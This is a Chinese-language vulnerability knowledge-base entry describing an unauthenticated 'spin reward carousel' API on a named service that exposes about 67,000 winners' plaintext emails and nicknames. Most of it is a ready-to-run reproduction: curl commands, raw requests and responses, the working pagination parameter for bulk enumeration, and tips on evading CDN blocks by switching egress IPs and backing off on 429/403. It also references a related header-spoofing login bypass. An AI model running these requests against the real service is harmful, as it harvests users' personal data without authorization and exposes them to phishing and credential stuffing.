# Aivora 转盘中奖轮播 GET /benefit/spin/reward/carousel 无鉴权（PII 批量泄露）

## 结论

`api.aivora.com` 的「中奖轮播」接口 `/benefit/spin/reward/carousel` **自身没有挂登录门**：

- 不需要 Cookie / Token / Authorization / exchange-token；
- 连 Aivora `/benefit` upstream 常见的自报 `Exchange-User` 头也不需要；
- 只需要任意 `Exchange-Language` / `Exchange-Device-Type` / `Exchange-Client` 客户端标识头 + `Origin` / `Referer`（值任意），即可拿到 `200 + code="0"`。

返回的 `data.items[]` 每条包含：

```
nickName          用户昵称（明文）
email             用户邮箱（明文，未脱敏）
rewardItemType    LUCK_COIN 等
rewardAmount      奖励数量
symbol
time              毫秒时间戳
```

`page` / `size` 均生效，`data.totalNum` 为全量中奖记录数（实测 67517），
`data.totalPage` 随 size 变化（size=20 时为 3376）⇒ **匿名可分页遍历约 6.7 万条历史中奖记录，批量采集用户邮箱 + 昵称**。

同域需要登录的接口匿名访问会明确报未登录（见「阴性对照」），所以这里的 `code=0` 是该 handler 自身缺鉴权，不是统一兜底。

## 前置条件

1. `api.aivora.com:443` 可达（边缘 `Server: CW` = 华为云 CDN；已见边缘 IP 104.166.162.40/42/44/183/185/187，上游 `api.aivora.com`）。
2. 零账号、零 Token、零 Cookie、零签名。
3. 不需要 `Exchange-User`（这一点是它与 KB `aivora-benefit-exchange-user-header-login-gate-bypass-idor` 的关键区别）。
4. 出口要求：直连公共出口（如 45.32.109.185）会被 CDN 403；本机若有 TUN/fake-IP/全局代理，用 `--noproxy '*'` 或显式 `-x socks4a://... --resolve ...` 钉出口，避免代理拦截页造成误判。

## 复现

### 0) 信道校准 / 一发定生死

```bash
curl.exe -sS -k --noproxy '*' -D - \
  'https://api.aivora.com/benefit/spin/reward/carousel?page=1&size=20' \
  -H 'Exchange-Language: en_US' \
  -H 'Exchange-Device-Type: web' \
  -H 'Exchange-Client: pc' \
  -H 'Origin: https://www.aivora.com' \
  -H 'Referer: https://www.aivora.com/' \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -H 'Accept: */*'
```

原始请求（实测抓包，逐字节核对过：没有 Cookie / Authorization / exchange-token）：

```http
GET /benefit/spin/reward/carousel?page=1&pageSize=500 HTTP/1.1
Host: api.aivora.com
Exchange-Language: en_US
Exchange-Device-Type: web
Exchange-Client: pc
Exchange-Device-Id: 5f2c9a1b-1111-2222-3333-444455556666
Origin: https://www.aivora.com
Referer: https://www.aivora.com/
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
Accept: */*
```

响应（HTTP 200 / application/json / 265B）：

```json
{"code":"0","msg":"success","data":{"items":[{"nickName":"a1pr***","email":"a1a***@<one-shot-domain>","rewardItemType":"LUCK_COIN","rewardAmount":"200","symbol":"","time":1793439453000}],"currentPage":1,"pageSize":1,"totalNum":67517,"totalPage":67517},"succ":true}
```

> 注意：`pageSize` 是**无效参数**——传 500 仍回显 `pageSize:1`。分页必须用 `size`。

### 1) 批量：size 生效

```http
GET /benefit/spin/reward/carousel?page=1&size=500 HTTP/1.1
Host: api.aivora.com
（同样无 Cookie / Token / Authorization）
```

响应：HTTP 200 / 70676B / `items` 500 条，字段同构，email 全部明文未脱敏。

| size | 响应大小 | 说明 |
|---|---|---|
| 500 | 70676B | 单发 500 条 |
| 200 | 28170B | 单发 200 条 |
| 20  | 2987B  | totalNum=67517、totalPage=3376 |

### 2) 遍历

```text
page = 1 .. totalPage   （size=20 时 totalPage=3376）
每页 items[].email / items[].nickName
```

实测总量 67517 条。采集时串行 ≥1.5s/请求，遇 429/403 退避并换出口；落盘只保留邮箱哈希/脱敏值，报告里不要写真实 PII。

### 3) 阴性对照（必做，用来排除"全局兜底"）

同一批抓包、同域、同样不带凭据：

| 接口 | 匿名响应 |
|---|---|
| `GET /customer/api/user/show/info` | 200 / 78B `{"code":"10002","msg":"Not-logged-in"}` |
| `GET /partners/api/*` | 42B `{"code":401,"msg":"Token cannot be empty"}` |
| `GET /benefit/spin/reward/carousel` | 200 / `{"code":"0","msg":"success",...}` ← 只有它放行 |

## 判据

| 观测 | 含义 |
|---|---|
| 200 + `code:"0"` + `succ:true` + `items[]` 非空 | 未授权读取成立 |
| `items[].email` 为明文、无 `*` 脱敏 | PII 泄露成立（不是昵称/头像这类公开字段） |
| `page` 改变 → items 变化 | 可分页遍历 |
| `size` 改变 → items 条数/响应体大小变化 | 批量能力成立 |
| `totalNum` 数万级 | 采集面已量化 |
| `pageSize` 改变 → 回显恒为 1 | 参数名是 `size`，别用 `pageSize` |
| 同域需登录接口匿名回 10002 / 401 | 排除全局兜底，缺陷在该 handler |

## 影响

匿名第三方可批量获取中奖用户的**邮箱 + 昵称 + 中奖时间/奖励**，规模 6.7 万条：

- 直接构成 PII 泄露（邮箱可用于后续钓鱼/撞库/定向社工）；
- 中奖记录与奖励金额可用于推断用户资金活动与活跃度；
- 无需注册、无需登录、难以在业务侧从正常流量中区分。

## 边界与未验证部分（如实记录）

- 本轮取证来自 task#2 的真实抓包（2026-10-31 12:17:45 GMT），**未做线上复核**；复核方式：换自有出口后同路径无票 GET。
- 样本行全部属于同一 probe 账号（`a1probe2` / 一次性域），因此「命中真实用户邮箱」是由**字段未脱敏 + 可分页 + totalNum=67517** 推断，未逐页采样真实用户邮箱。
- 未验证写入面（不涉及），只做只读。

## 失败常见原因

1. **直连被 CDN 403**：本环境直连 45.32.109.185 即 403，换出口后再试，不要判接口不存在。
2. **漏带 `Exchange-*` / `Origin` / `Referer`**：部分边缘节点回 403/404。
3. **用 `pageSize` 调分页**：被忽略，看起来"分页不生效"。
4. **本机全局代理劫持**：响应体不是 `code/msg` 信封，先做信道校准（`--noproxy '*'` 或显式 socks + `--resolve`）。
5. **把它和 `/benefit/spin/reward/rank` 混淆**：rank 是另一路径，本条只讲 carousel。

## 关联条目

- KB `aivora-benefit-exchange-user-header-login-gate-bypass-idor`：同 `/benefit` upstream，但那条是「登录门只信自报 `Exchange-User` 头」的跨属主 IDOR（读优惠券/任务）；**本条不需要任何身份头**，是 handler 级缺鉴权导致的公开 PII 面。两者互补，不要互相替代。